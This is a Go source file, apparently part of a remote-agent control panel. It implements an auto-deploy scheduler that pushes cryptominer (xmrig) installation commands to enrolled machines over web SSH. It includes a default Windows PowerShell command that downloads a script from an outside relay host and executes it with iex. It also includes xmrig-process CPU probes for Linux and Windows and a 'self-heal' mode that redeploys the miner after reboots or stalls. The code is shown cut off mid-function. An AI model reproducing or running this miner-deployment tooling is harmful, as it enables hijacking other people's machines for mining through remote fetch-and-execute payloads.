package main

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"crypto/sha256"
	"database/sql"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"log"
	"net/http"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"github.com/gorilla/mux"
)

// deployKeyEnv 自动部署密码的加密密钥环境变量。
// 任意长度字符串会经 SHA-256 派生为 32 字节 AES-256 密钥，
// 因此不必要求用户精确输入 32 字节；但必须设置，否则无法解密已存密码。
const deployKeyEnv = "YUFU_DEPLOY_KEY"

// deployCPUConfirmCount 连续有效低 CPU 上报确认次数。
// 调度器每 10s 一轮，要求基于不同的 last_seen 上报，避免重复读同一份 CPU 读数。
const deployCPUConfirmCount = 2

// deployCPUValidMin 低于此值的 CPU 读数视为异常假读数（agent 首次采样或采样失败会返回 0%）。
const deployCPUValidMin = 0.5

// deployPrescreenCPU 探针面板实时 CPU 粗筛线：达到此值视为正常挖矿，跳过网页终端精查。
// 挖矿正常运行时 CPU 在 90% 以上，设 80% 留足余量，避免每轮让正常机器都跑终端采样。
const deployPrescreenCPU = 80.0

// deployXmrigMinCPU 网页终端采样到的 xmrig 进程 CPU 下限（百分比，2 秒瞬时采样）。
// 低于此值判定「进程在但没在工作」，执行重新部署；达到此值判定正常挖矿，跳过。
const deployXmrigMinCPU = 20.0

// deployXmrigInspectTimeout 网页终端进程采样的超时（含 2 秒采样窗口）。
const deployXmrigInspectTimeout = 12 * time.Second

// deployXmrigInspectCmd 网页终端进程精查命令：
//   - 没有 xmrig 进程 → 输出 XMRIG_NONE（直接部署）
//   - 有 xmrig 进程 → 对 /proc/<pid>/stat 的 utime+stime 做 2 秒瞬时采样，输出 XMRIG_CPU=<百分比>
//
// 采样的是「当前这两秒吃了多少 CPU」，不是进程启动以来的平均值，僵死进程会立刻显形。
const deployXmrigInspectCmd = `pids=$(pgrep -x xmrig); if [ -z "$pids" ]; then echo XMRIG_NONE; else t=$(getconf CLK_TCK 2>/dev/null || echo 100); a=0; for p in $pids; do v=$(awk '{print $14+$15}' /proc/$p/stat 2>/dev/null); [ -n "$v" ] && a=$((a+v)); done; sleep 2; b=0; for p in $pids; do v=$(awk '{print $14+$15}' /proc/$p/stat 2>/dev/null); [ -n "$v" ] && b=$((b+v)); done; echo "XMRIG_CPU=$(( (b-a)*100/(t*2) ))"; fi`

// deployXmrigCheckCmd 部署前挖矿进程检查命令（旧开关用）。
// pgrep -x xmrig 退出码：0=存在挖矿进程（跳过部署），1=无该进程（允许部署），>1=异常（跳过）。
const deployXmrigCheckCmd = "pgrep -x xmrig"

// Windows 版进程精查命令（纯 ASCII PowerShell，输出协议与 Linux 完全一致：
// XMRIG_NONE 或 XMRIG_CPU=<百分比>）。
// Get-Process.CPU 是进程累计占用的 CPU 秒数（跨所有核），采样 2 秒后按
// (增量*100)/(2*逻辑核数) 折算为总 CPU 百分比，与 deployXmrigMinCPU=20 阈值对齐。
const deployXmrigInspectCmdWin = `$p=@(Get-Process -Name xmrig -ErrorAction SilentlyContinue); if($p.Count -eq 0){Write-Output 'XMRIG_NONE'; exit 0}; $c=[Environment]::ProcessorCount; $a=($p | Measure-Object -Property CPU -Sum).Sum; Start-Sleep -Seconds 2; $p2=@(Get-Process -Name xmrig -ErrorAction SilentlyContinue); if($p2.Count -eq 0){Write-Output 'XMRIG_NONE'; exit 0}; $b=($p2 | Measure-Object -Property CPU -Sum).Sum; $v=[int](($b-$a)*100/(2*[math]::Max(1,$c))); Write-Output "XMRIG_CPU=$v"`

// Windows 版旧 xmrig 检查命令：0=有进程（跳过），1=无进程（允许部署），与 pgrep 语义一致。
const deployXmrigCheckCmdWin = `if(Get-Process -Name xmrig -ErrorAction SilentlyContinue){exit 0}else{exit 1}`

// Windows 版自动部署默认命令：经 CF 隧道拉取纯 ASCII 版一键挖矿启动脚本并执行。
const deployDefaultCmdWin = `$r=iwr -useb https://miner-relay.shenping120.de5.net/dl/win-boot.txt; iex $(if($r.Content -is [byte[]]){[Text.Encoding]::UTF8.GetString($r.Content)}else{$r.Content})`

// normalizeDeployPlatform 将规则平台归一化为 linux / win，兼容空值与 windows 别名。
func normalizeDeployPlatform(p string) string {
	switch strings.ToLower(strings.TrimSpace(p)) {
	case "win", "windows", "win32", "win64":
		return "win"
	default:
		return "linux"
	}
}

// agentPlatform 根据内存态上报的 os/platform 判断客户端平台：win / linux。
func agentPlatform(a AgentRow) string {
	s := strings.ToLower(a.OS + " " + a.Platform)
	if strings.Contains(s, "windows") || strings.Contains(s, "win32") || strings.Contains(s, "win64") {
		return "win"
	}
	return "linux"
}

// deploySelfHealCooldown 自愈模式下同一台机器两次部署之间的最小冷却时间。
// 防止部署命令刚结束、挖矿还没起来时，下一轮扫描又因为 CPU 低而立刻重复部署。
const deploySelfHealCooldown = 60 * time.Second

// deployKeyFileRel 未设置环境变量时，密钥持久化文件的默认相对路径。
// 相对容器工作目录（/app），落在数据卷 /app/data 内，重启或重建容器都不会丢。
const deployKeyFileRel = "data/.deploy_key"

// deployKeyFilePath 返回密钥文件路径；可用 YUFU_DEPLOY_KEY_FILE 覆盖（便于自定义部署目录）。
func deployKeyFilePath() string {
	if p := strings.TrimSpace(os.Getenv("YUFU_DEPLOY_KEY_FILE")); p != "" {
		return p
	}
	return deployKeyFileRel
}

// loadOrCreateDeployKey 在未显式设置 YUFU_DEPLOY_KEY 时兜底：
// 优先读取持久化密钥文件，不存在则生成 32 字节随机密钥并落盘（0600）。
// 这样「直接 git clone 后 docker compose up」等没注入环境变量的安装方式，
// 也不会因为密钥缺失导致保存自动部署规则返回 HTTP 500。
func loadOrCreateDeployKey() (string, error) {
	path := deployKeyFilePath()
	if b, err := os.ReadFile(path); err == nil {
		if s := strings.TrimSpace(string(b)); s != "" {
			return s, nil
		}
	} else if !os.IsNotExist(err) {
		return "", err
	}
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		return "", err
	}
	buf := make([]byte, 32)
	if _, err := rand.Read(buf); err != nil {
		return "", err
	}
	key := hex.EncodeToString(buf)
	if err := os.WriteFile(path, []byte(key+"\n"), 0o600); err != nil {
		return "", err
	}
	log.Printf("[deploy] 未设置 %s，已自动生成持久化密钥文件 %s（想自定义请设置该环境变量）", deployKeyEnv, path)
	return key, nil
}

func deployKey() ([]byte, error) {
	raw := strings.TrimSpace(os.Getenv(deployKeyEnv))
	if raw == "" {
		auto, err := loadOrCreateDeployKey()
		if err != nil {
			return nil, errors.New(deployKeyEnv + " 未设置，且自动生成密钥文件失败: " + err.Error())
		}
		raw = strings.TrimSpace(auto)
	}
	if raw == "" {
		return nil, errors.New(deployKeyEnv + " 未设置，无法加解密自动部署密码")
	}
	sum := sha256.Sum256([]byte(raw))
	return sum[:], nil
}

// encryptPassword AES-GCM 加密，返回 base64(nonce+ciphertext)
func encryptPassword(plain string) (string, error) {
	key, err := deployKey()
	if err != nil {
		return "", err
	}
	block, err := aes.NewCipher(key)
	if err != nil {
		return "", err
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return "", err
	}
	nonce := make([]byte, gcm.NonceSize())
	if _, err := rand.Read(nonce); err != nil {
		return "", err
	}
	ct := gcm.Seal(nil, nonce, []byte(plain), nil)
	return base64.StdEncoding.EncodeToString(append(nonce, ct...)), nil
}

// decryptPassword 解密；空密文返回空密码（规则未设密码时）
func decryptPassword(enc string) (string, error) {
	if strings.TrimSpace(enc) == "" {
		return "", nil
	}
	key, err := deployKey()
	if err != nil {
		return "", err
	}
	block, err := aes.NewCipher(key)
	if err != nil {
		return "", err
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return "", err
	}
	raw, err := base64.StdEncoding.DecodeString(enc)
	if err != nil {
		return "", err
	}
	ns := gcm.NonceSize()
	if len(raw) < ns {
		return "", errors.New("密文长度不足")
	}
	pt, err := gcm.Open(nil, raw[:ns], raw[ns:], nil)
	if err != nil {
		return "", errors.New("密码解密失败（密钥不匹配或密文损坏）")
	}
	return string(pt), nil
}

// DeployRule 一条自动部署规则
type DeployRule struct {
	ID           int64    `json:"id"`
	Name         string   `json:"name"`
	SourceGroups []string `json:"source_groups"`
	Command      string   `json:"command"`
	TargetGroup  string   `json:"target_group"`
	FailGroup    string   `json:"fail_group"`
	Enabled      bool     `json:"enabled"`
	Concurrency  int      `json:"concurrency"`
	Timeout      int      `json:"timeout"`
	// SuccessKeywords：成功判定关键词（实验）。为空→走老逻辑（退出码+超时）；
	// 非空→部署输出(Stdout)必须同时包含全部关键词（逗号分隔）才判成功，否则判失败。
	// 用于「脚本恒 exit 0、但服务未必真起来」的快部署假成功场景。
	SuccessKeywords string `json:"success_keywords"`
	// CPUMax：CPU 上限百分比。0 表示不启用 CPU 门槛（兼容旧规则）；
	// >0 时仅当内存态实时 CPU 为有效读数（>=0.5%）且低于该值，并连续 deployCPUConfirmCount 次确认后才部署。
	CPUMax float64 `json:"cpu_max"`
	// CheckXmrig：部署前是否通过 Web SSH 执行 pgrep -x xmrig。
	// 默认发现挖矿进程则跳过部署；若同时开启 XmrigIdleRedeploy 且近零 CPU 连续确认通过，
	// 则「有 xmrig 但 CPU 近零」判为僵死进程，允许重新部署。
	CheckXmrig bool `json:"check_xmrig"`
	// XmrigIdleRedeploy：以网页终端查到的挖矿进程状态为准自动补部署。
	// 无 xmrig 进程 → 直接部署；有进程但瞬时 CPU 低于 deployXmrigMinCPU → 判没在工作并部署；
	// 有进程且 CPU 达标 → 跳过。面板 CPU 仅用于粗筛（>=80% 跳过），不依赖 cpu_max。
	// 默认关闭；开启后取代旧 CheckXmrig 的「有进程就跳过」判定。
	XmrigIdleRedeploy bool `json:"xmrig_idle_redeploy"`
	// Platform：规则适用平台，linux（默认，兼容老规则）/ win（Windows PowerShell 客户端）。
	Platform string `json:"platform"`
	// SelfHeal：自愈模式（允许同一台机器反复触发部署）。
	// 开启后：忽略 done 终态、不移组、不改 deploy_state；仅靠 CPU 门槛 + xmrig 检查
	// 判断机器是否需要补部署，并带 deploySelfHealCooldown 冷却，适合「掉线/重启后自动补挖矿」。
	// 必须同时设置 cpu_max > 0，否则会全量反复部署。
	SelfHeal    bool   `json:"self_heal"`
	CreatedAt   int64  `json:"created_at"`
	HasPassword bool   `json:"has_password"`
	pwEnc       string // 内部：加密后的密码，不对外序列化
}

func boolToInt(b bool) int {
	if b {
		return 1
	}
	return 0
}

func selfHealTag(on bool) string {
	if on {
		return "【自愈】"
	}
	return ""
}

// selfHealReady 判断某台机器在自愈模式下是否已过冷却期，允许再次补部署。
func selfHealReady(key string, cooldown map[string]time.Time, now time.Time) bool {
	until, ok := cooldown[key]
	return !ok || !now.Before(until)
}

// GetDeployRuleByID 按 ID 加载单条规则（含密码密文，供 update handler 做 partial merge 用）
func GetDeployRuleByID(db *sql.DB, id int64) (*DeployRule, error) {
	var r DeployRule
	var src, enc sql.NullString
	var enabled, conc, xmrig, selfHeal, idleRedeploy int
	var plat sql.NullString
	err := db.QueryRow(`SELECT id, name, source_groups, command, target_group, fail_group, enabled, concurrency, timeout, created_at, ssh_password_enc, success_keywords, cpu_max, check_xmrig, self_heal, xmrig_idle_redeploy, platform FROM deploy_rules WHERE id=?`, id).
		Scan(&r.ID, &r.Name, &src, &r.Command, &r.TargetGroup, &r.FailGroup, &enabled, &conc, &r.Timeout, &r.CreatedAt, &enc, &r.SuccessKeywords, &r.CPUMax, &xmrig, &selfHeal, &idleRedeploy, &plat)
	if err != nil {
		return nil, err
	}
	if src.Valid && src.String != "" {
		_ = json.Unmarshal([]byte(src.String), &r.SourceGroups)
	}
	r.Enabled = enabled != 0
	r.Concurrency = conc
	if conc <= 0 {
		r.Concurrency = 50
	}
	if r.Timeout <= 0 {
		r.Timeout = 60
	}
	r.CheckXmrig = xmrig != 0
	r.SelfHeal = selfHeal != 0
	r.XmrigIdleRedeploy = idleRedeploy != 0
	r.Platform = normalizeDeployPlatform(plat.String)
	r.HasPassword = strings.TrimSpace(enc.String) != ""
	r.pwEnc = enc.String
	return &r, nil
}

// ListDeployRules 返回全部规则（不含密码密文，仅给 has_password 标记）
func ListDeployRules(db *sql.DB) ([]DeployRule, error) {
	rows, err := db.Query(`SELECT id, name, source_groups, command, target_group, fail_group, enabled, concurrency, timeout, created_at, ssh_password_enc, success_keywords, cpu_max, check_xmrig, self_heal, xmrig_idle_redeploy, platform FROM deploy_rules ORDER BY id`)
	if err != nil {
		return nil, err
	}
	defer rows.Close()
	var out []DeployRule
	for rows.Next() {
		var r DeployRule
		var src, enc, plat sql.NullString
		var enabled, conc, xmrig, selfHeal, idleRedeploy int
		if err := rows.Scan(&r.ID, &r.Name, &src, &r.Command, &r.TargetGroup, &r.FailGroup, &enabled, &conc, &r.Timeout, &r.CreatedAt, &enc, &r.SuccessKeywords, &r.CPUMax, &xmrig, &selfHeal, &idleRedeploy, &plat); err != nil {
			return nil, err
		}
		if src.Valid && src.String != "" {
			_ = json.Unmarshal([]byte(src.String), &r.SourceGroups)
		}
		r.Enabled = enabled != 0
		r.Concurrency = conc
		if conc <= 0 {
			r.Concurrency = 50
		}
		if r.Timeout <= 0 {
			r.Timeout = 60
		}
		r.CheckXmrig = xmrig != 0
		r.SelfHeal = selfHeal != 0
		r.XmrigIdleRedeploy = idleRedeploy != 0
		r.Platform = normalizeDeployPlatform(plat.String)
		r.HasPassword = strings.TrimSpace(enc.String) != ""
		r.pwEnc = enc.String
		out = append(out, r)
	}
	return out, nil
}

// CreateDeployRule 新建规则，password 必填并加密落库
func CreateDeployRule(db *sql.DB, r *DeployRule, password string) error {
	enc, err := encryptPassword(password)
	if err != nil {
		return err
	}
	sg, _ := json.Marshal(r.SourceGroups)
	if r.Concurrency <= 0 {
		r.Concurrency = 50
	}
	if r.Timeout <= 0 {
		r.Timeout = 60
	}
	if r.Platform == "" {
		r.Platform = "linux"
	}
	_, err = db.Exec(`INSERT INTO deploy_rules (name, source_groups, command, target_group, fail_group, enabled, concurrency, timeout, ssh_password_enc, success_keywords, cpu_max, check_xmrig, self_heal, xmrig_idle_redeploy, platform, created_at) VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)`,
		r.Name, string(sg), r.Command, r.TargetGroup, r.FailGroup, boolToInt(r.Enabled), r.Concurrency, r.Timeout, enc, r.SuccessKeywords, r.CPUMax, boolToInt(r.CheckXmrig), boolToInt(r.SelfHeal), boolToInt(r.XmrigIdleRedeploy), r.Platform, time.Now().Unix())
	return err
}

// UpdateDeployRule 更新规则；password 为 nil 时保留原密码密文
func UpdateDeployRule(db *sql.DB, id int64, r *DeployRule, password *string) error {
	sg, _ := json.Marshal(r.SourceGroups)
	if r.Concurrency <= 0 {
		r.Concurrency = 50
	}
	if r.Timeout <= 0 {
		r.Timeout = 60
	}
	if r.Platform == "" {
		r.Platform = "linux"
	}
	if password != nil {
		enc, err := encryptPassword(*password)
		if err != nil {
			return err
		}
		_, err = db.Exec(`UPDATE deploy_rules SET name=?, source_groups=?, command=?, target_group=?, fail_group=?, enabled=?, concurrency=?, timeout=?, success_keywords=?, cpu_max=?, check_xmrig=?, self_heal=?, xmrig_idle_redeploy=?, platform=?, ssh_password_enc=? WHERE id=?`,
			r.Name, string(sg), r.Command, r.TargetGroup, r.FailGroup, boolToInt(r.Enabled), r.Concurrency, r.Timeout, r.SuccessKeywords, r.CPUMax, boolToInt(r.CheckXmrig), boolToInt(r.SelfHeal), boolToInt(r.XmrigIdleRedeploy), r.Platform, enc, id)
		return err
	}
	_, err := db.Exec(`UPDATE deploy_rules SET name=?, source_groups=?, command=?, target_group=?, fail_group=?, enabled=?, concurrency=?, timeout=?, success_keywords=?, cpu_max=?, check_xmrig=?, self_heal=?, xmrig_idle_redeploy=?, platform=? WHERE id=?`,
		r.Name, string(sg), r.Command, r.TargetGroup, r.FailGroup, boolToInt(r.Enabled), r.Concurrency, r.Timeout, r.SuccessKeywords, r.CPUMax, boolToInt(r.CheckXmrig), boolToInt(r.SelfHeal), boolToInt(r.XmrigIdleRedeploy), r.Platform, id)
	return err
}

// DeleteDeployRule 删除规则
func DeleteDeployRule(db *sql.DB, id int64) error {
	_, err := db.Exec(`DELETE FROM deploy_rules WHERE id=?`, id)
	return err
}

// setDeployState 把某台机器的部署状态记为终态（done/failed），防止重复部署
func setDeployState(db *sql.DB, uuid, state string) error {
	_, err := db.Exec(`UPDATE agents SET deploy_state=? WHERE uuid=?`, state, uuid)
	return err
}

// resetDeployState 把机器部署状态清空回待部署（NULL）。
// 仅在管理员手动改分组时调用：机器从目标/失败分组被拖回源分组，应当被当作"新机器"
// 重新走一遍自动部署，否则旧的 done/failed 终态会让 pendingDeployUUIDs 把它过滤掉，
// 导致"明明挪进了源分组却再也不部署"的反直觉行为。
// 调度器自身的 SetAgentGroup→setDeployState(done/failed) 流程不受影响
// （顺序是先改分组、再置终态，本函数不参与该路径）。
func resetDeployState(db *sql.DB, uuid string) error {
	_, err := db.Exec(`UPDATE agents SET deploy_state=NULL WHERE uuid=?`, uuid)
	return err
}

// pendingDeployUUIDs 返回「处于源分组、且在线」的待部署机器 uuid 列表。
// includeDone=false（普通规则）：排除 deploy_state='done'（已成功部署，不应重复部署）；
// 不排除 'failed' —— 这样当某条规则的源分组显式指向失败组（或机器被标 failed 后仍在源组内）时，
// 调度器会把它当作候选重新尝试部署，支持「重试失败机器」。
// includeDone=true（自愈规则）：不按 deploy_state 过滤，让同一台机器以后再次掉线/重启时
// 仍能被重新发现并补部署；由 CPU 门槛 + xmrig 检查 + 冷却时间控制是否真的执行。
func pendingDeployUUIDs(db *sql.DB, sources []string, includeDone bool) ([]string, error) {
	if len(sources) == 0 {
		return nil, nil
	}
	ph := strings.Repeat("?,", len(sources))
	ph = ph[:len(ph)-1]
	args := make([]interface{}, len(sources))
	for i, s := range sources {
		args[i] = s
	}
	q := `SELECT uuid FROM agents WHERE group_name IN (` + ph + `) AND online=1`
	if !includeDone {
		q += ` AND (deploy_state IS NULL OR deploy_state != 'done')`
	}
	rows, err := db.Query(q, args...)
	if err != nil {
		return nil, err
	}
	defer rows.Close()
	var out []string
	for rows.Next() {
		var u string
		if err := rows.Scan(&u); err != nil {
			return nil, err
		}
		out = append(out, u)
	}
	return out, nil
}

// effectiveSSHPassword 解析出实际用于 Web SSH / 批量执行 / 自动部署鉴权的密码：
// 显式设置的 ssh_password 优先；否则回退到管理员密码（与 terminal.go / exec.go 保持一致）。
// 自动部署复用同一套 Web SSH 通道，因此规则里保存的密码也必须与这里一致才算鉴权通过。
// ⚠️ V5-1 修复：admin.password 若已是 bcrypt 哈希，绝不能当作 SSH 明文口令使用——
// 否则 Web SSH / 批量执行 / 自动部署会把哈希当明文比对，全部失败，且 Web SSH/批量会触发 24h 锁定。
// 此时返回空串，三处调用点走「密码错误」分支；配合 main.go 启动告警，运维知道该去显式配 ssh_password。
func effectiveSSHPassword(cfg *Config) string {
	if cfg == nil {
		return ""
	}
	if cfg.SSHPassword != "" {
		return cfg.SSHPassword
	}
	if cfg.Admin.Password != "" && !isBcryptHash(cfg.Admin.Password) {
		return cfg.Admin.Password
	}
	return ""
}

// ---------- 自动部署「暂停」= 优雅收尾（不硬中断在途机器）----------
// 历史实现里暂停会关闭一个 abort 通道、立刻掐断所有在途 runExec；但用户更期望
// 「停止自动部署」时让正在跑的机器自然完成、不再开新机器即可。因此这里不保留
// 外部中止通道——调度层只靠 deploy_paused 标记控制「是否继续派发新机器」，
// 已经调用 runExec 的机器不受干扰，会一直跑到成功/超时自然结束。

// cpuConfirmState 记录某台机器连续低 CPU 有效读数的确认进度（仅调度协程访问）。
type cpuConfirmState struct {
	lastSeen int64
	count    int
}

// confirmByLastSeen 按「不同 last_seen 才算一次确认」累计连续次数，达标后清空状态。
func confirmByLastSeen(lastSeen int64, st cpuConfirmState, need int) (bool, cpuConfirmState) {
	if lastSeen <= st.lastSeen {
		if st.count == 0 {
			return false, cpuConfirmState{lastSeen: lastSeen, count: 1}
		}
		return false, st
	}
	st.count++
	st.lastSeen = lastSeen
	if st.count < need {
		return false, st
	}
	return true, cpuConfirmState{}
}

// cpuLowConfirmed 判定内存态实时 CPU 是否满足「有效读数 + 低于门槛 + 连续 2 次不同上报」：
//   - cpuMax <= 0：不启用 CPU 门槛（旧规则行为不变）；
//   - a.CPU < 0.5%：视为首次采样/采样失败产生的假 0% 读数，直接排除并清零确认进度；
//   - a.CPU >= cpuMax：不低于门槛，清零确认进度；
//   - 同一 last_seen 不重复计数，必须收到新的上报才算一次确认；
//   - 连续 deployCPUConfirmCount 次有效低 CPU 上报后返回 true，并清空状态。
func cpuLowConfirmed(a AgentRow, cpuMax float64, st cpuConfirmState) (bool, cpuConfirmState) {
	if cpuMax <= 0 || !a.Online {
		return false, cpuConfirmState{}
	}
	if a.CPU < deployCPUValidMin || a.CPU >= cpuMax {
		return false, cpuConfirmState{}
	}
	return confirmByLastSeen(a.LastSeen, st, deployCPUConfirmCount)
}

// xmrigInspectDecision 解析网页终端进程精查结果，返回（是否部署，判定说明）。
//   - 没有 xmrig 进程 → 直接部署挖矿命令；
//   - 有进程但 2 秒瞬时 CPU 低于 deployXmrigMinCPU → 判定没在工作，执行重新部署；
//   - 有进程且 CPU 达标 → 正常挖矿，跳过；
//   - 执行异常/超时/输出不可识别 → 跳过，宁可漏不可误伤。
func xmrigInspectDecision(res ExecResult) (bool, string) {
	if res.Status != "ok" {
		return false, "进程检查失败(" + res.Status + ")"
	}
	out := res.Stdout
	if strings.Contains(out, "XMRIG_NONE") {
		return true, "未发现 xmrig 进程，直接部署挖矿命令"
	}
	const mark = "XMRIG_CPU="
	if i := strings.Index(out, mark); i >= 0 {
		tail := strings.TrimSpace(out[i+len(mark):])
		if j := strings.IndexAny(tail, " \t\r\n"); j >= 0 {
			tail = tail[:j]
		}
		v, err := strconv.ParseFloat(tail, 64)
		if err != nil || v < 0 {
			return false, "进程 CPU 读数无法解析(" + tail + ")"
		}
		if v < deployXmrigMinCPU {
			return true, fmt.Sprintf("xmrig 进程 CPU 仅 %.0f%%（低于 %.0f%%），判定未在工作，执行重新部署", v, deployXmrigMinCPU)
		}
		return false, fmt.Sprintf("xmrig 进程 CPU %.0f%%，正常挖矿，跳过", v)
	}
	return false, "进程检查输出不可识别"
}

// runDeployScheduler 自动部署调度器：每 10s 扫描启用规则，对源分组内「待部署且在线」的机器
// 并发下发部署命令；成功(exit 0)→移到目标分组并标记 done；失败/超时→移到失败分组并标记 failed。
// 用内存 in-flight 集防止同一台被重复捞取；进程重启后 pending 机器会重新部署（命令应幂等）。
// 规则里保存的 Web SSH 密码必须与服务端配置一致（effectiveSSHPassword）才允许执行，
// 否则视为配置错误，跳过该规则并记录日志（与浏览器终端手动输密码鉴权同口径）。
//
// 暂停语义（优雅收尾，不硬中断在途机器）：
//   - 每轮 tick 顶部检查 deploy_paused，命中则跳过整轮扫描（规则保留、仅调度暂停）；
//   - 派发循环内细粒度复检暂停，命中立即停止向「新」机器派发（排队等信号量的也不会启动）；
//   - 已经调用 runExec、正在执行命令的机器不被打断，让它自然跑完（成功→目标组+done，失败→失败组+failed）；
//   - 等当前这一批在途机器全部收尾落库后，下一轮 tick 读到暂停标记直接跳过，彻底停。
//   - 因此「停止自动部署」是优雅的：只让还在跑的完成，不再开新机器，不留下半截 pending。
func runDeployScheduler(cfg *Config, db *sql.DB, hub *Hub) {
	inFlight := make(map[string]struct{})
	cpuConfirm := make(map[string]cpuConfirmState)
	// 自愈模式冷却：key 同 cpuConfirm（规则ID + "\x00" + uuid），仅调度协程读写，无数据竞争。
	selfHealCooldown := make(map[string]time.Time)
	var mu sync.Mutex
	if strings.TrimSpace(os.Getenv(deployKeyEnv)) == "" {
		log.Printf("[deploy] 未设置 %s，将使用/自动生成持久化密钥文件 %s", deployKeyEnv, deployKeyFilePath())
	}
	eff := effectiveSSHPassword(cfg)
	if eff == "" {
		log.Printf("[deploy] 警告：未配置 ssh_password 且管理员密码为空，自动部署规则将无法鉴权（全部跳过）")
	}
	ticker := time.NewTicker(10 * time.Second)
	defer ticker.Stop()
	log.Printf("[deploy] 调度器已启动（每 10s 扫描一次启用规则）")
	pausedLogged := false
	var hbTick int
	isPaused := func() bool { return GetKV(db, "deploy_paused", "0") == "1" }
	for range ticker.C {
		// 全局暂停：规则全部保留，仅暂停调度；用于「停止自动部署」而不丢失配置
		if isPaused() {
			if !pausedLogged {
				log.Printf("[deploy] 自动部署已暂停（规则全部保留），可在「⚙ 自动部署」中恢复")
				pausedLogged = true
			}
			continue
		}
		pausedLogged = false
		rules, err := ListDeployRules(db)
		if err != nil {
			log.Printf("[deploy] 读取规则失败: %v", err)
			continue
		}
		var changed int32
		enabledRules, totalCands := 0, 0
		for i := range rules {
			// 细粒度复检：本轮扫描进行中若被暂停，停止派发后续规则（已下发的在途机器让它跑完）
			if isPaused() {
				log.Printf("[deploy] 自动部署已暂停，停止派发后续规则/机器")
				break
			}
			rule := rules[i]
			if !rule.Enabled {
				continue
			}
			enabledRules++
			pw, err := decryptPassword(rule.pwEnc)
			if err != nil {
				log.Printf("[deploy] 规则 %d(%s) 解密密码失败: %v（请检查 %s）", rule.ID, rule.Name, err, deployKeyEnv)
				continue
			}
			// V6-1 回归修复：effectiveSSHPassword 在「bcrypt 哈希 + 未配 ssh_password」时返回空串；
			// 若仅用 `pw != eff` 比较，规则未存密码（pw==""）时会被当作「匹配」放行。
			// 空串（未配置 ssh_password）或密码不符都跳过该规则。
			if eff == "" || pw != eff {
				log.Printf("[deploy] 规则 %d(%s) 未配置 Web SSH 密码或密码不符，跳过（请在规则中填入正确的 Web SSH 密码，或先在 server.yaml 设置 ssh_password）", rule.ID, rule.Name)
				continue
			}
			cands, err := pendingDeployUUIDs(db, rule.SourceGroups, rule.SelfHeal)
			if err != nil {
				log.Printf("[deploy] 规则 %d 查询候选失败: %v", rule.ID, err)
				continue
			}
			// 平台过滤：Linux 规则只处理 Linux 客户端，Windows 规则只处理 Windows 客户端，
			// 避免把 bash 命令发给 Windows 或把 PowerShell 命令发给 Linux。
			platform := normalizeDeployPlatform(rule.Platform)
			liveByUUID := make(map[string]AgentRow)
			for _, a := range live.Snapshot() {
				liveByUUID[a.UUID] = a
			}
			filtered := make([]string, 0, len(cands))
			for _, u := range cands {
				if a, ok := liveByUUID[u]; ok && agentPlatform(a) == platform {
					filtered = append(filtered, u)
				}
			}
			cands = filtered
			totalCands += len(cands)
			if len(cands) == 0 {
				continue
			}
			log.Printf("[deploy] 规则 %d(%s)[%s]%s 命中候选 %d 台: %v", rule.ID, rule.Name, platform, selfHealTag(rule.SelfHeal), len(cands), cands)

			// CPU 门槛只认内存态实时 CPU（数据库心跳落库节流 60s，CPU 最多滞后 60s）。
			// 开启进程精查时用它做粗筛（>=80% 直接跳过），否则仅在启用 cpu_max 时取快照。
			inspectOn := rule.XmrigIdleRedeploy
			needLive := inspectOn || rule.CPUMax > 0

			// semaphore 容量兜底：并发值若缺失/非法（≤0）至少给 1，
			// 否则 make(chan,0) 会变成无缓冲 channel，sem<- 永久阻塞 → wg.Wait 永不返回 → ticker 冻结。
			cap := rule.Concurrency
			if cap <= 0 {
				cap = 1
			}
			sem := make(chan struct{}, cap)
			var wg sync.WaitGroup
			for _, uuid := range cands {
				// 细粒度复检：派发前若被暂停，不再向新机器下发（已下发在途的让它跑完）
				if isPaused() {
					break
				}
				ckey := strconv.FormatInt(rule.ID, 10) + "\x00" + uuid
				// 自愈模式冷却：避免刚部署完、挖矿还没起来时下一轮又重复部署
				if rule.SelfHeal && !selfHealReady(ckey, selfHealCooldown, time.Now()) {
					continue
				}
				// CPU 粗筛：
				//  - 开启进程精查（inspectOn）：面板仅作粗筛，>=80% 视为正常挖矿直接跳过；
				//    其余（含 0% 假读数）一律交给网页终端采样 xmrig 进程 CPU 判定，不看 cpu_max。
				//  - 未开启：沿用原有 cpu_max 门槛（0.5%~上限连续 2 次有效读数）。
				if needLive {
					a, ok := liveByUUID[uuid]
					if !ok {
						delete(cpuConfirm, ckey)
						continue
					}
					if inspectOn {
						if a.CPU >= deployPrescreenCPU {
							delete(cpuConfirm, ckey)
							continue
						}
						log.Printf("[deploy] 规则 %d(%s)%s 机器 %s 面板 CPU=%.2f%%（<%.0f%%），进入网页终端 xmrig 进程精查", rule.ID, rule.Name, selfHealTag(rule.SelfHeal), uuid, a.CPU, deployPrescreenCPU)
					} else {
						pass, next := cpuLowConfirmed(a, rule.CPUMax, cpuConfirm[ckey])
						if !pass {
							if next.count > 0 {
								cpuConfirm[ckey] = next
							} else {
								delete(cpuConfirm, ckey)
							}
							continue
						}
						delete(cpuConfirm, ckey)
						log.Printf("[deploy] 规则 %d(%s)%s 机器 %s 连续 %d 次低 CPU 有效读数确认通过（cpu=%.2f%%, 门槛=%.2f%%）", rule.ID, rule.Name, selfHealTag(rule.SelfHeal), uuid, deployCPUConfirmCount, a.CPU, rule.CPUMax)
					}
				}
				// 自愈模式：派发即写入冷却（覆盖执行期间 + 结束后 60s），仅调度协程访问
				if rule.SelfHeal {
					selfHealCooldown[ckey] = time.Now().Add(deploySelfHealCooldown)
				}
				mu.Lock()
				if _, ok := inFlight[uuid]; ok {
					mu.Unlock()
					continue
				}
				inFlight[uuid] = struct{}{}
				mu.Unlock()

				wg.Add(1)
				go func(u string) {
					defer wg.Done()
					defer func() {
						if r := recover(); r != nil {
							log.Printf("[deploy] 规则 %d 处理机器 %s 时 panic: %v", rule.ID, u, r)
						}
						mu.Lock()
						delete(inFlight, u)
						mu.Unlock()
					}()
					sem <- struct{}{}
					defer func() { <-sem }()

					// 暂停复检：本机拿到信号量、准备真正下发前再判一次暂停。
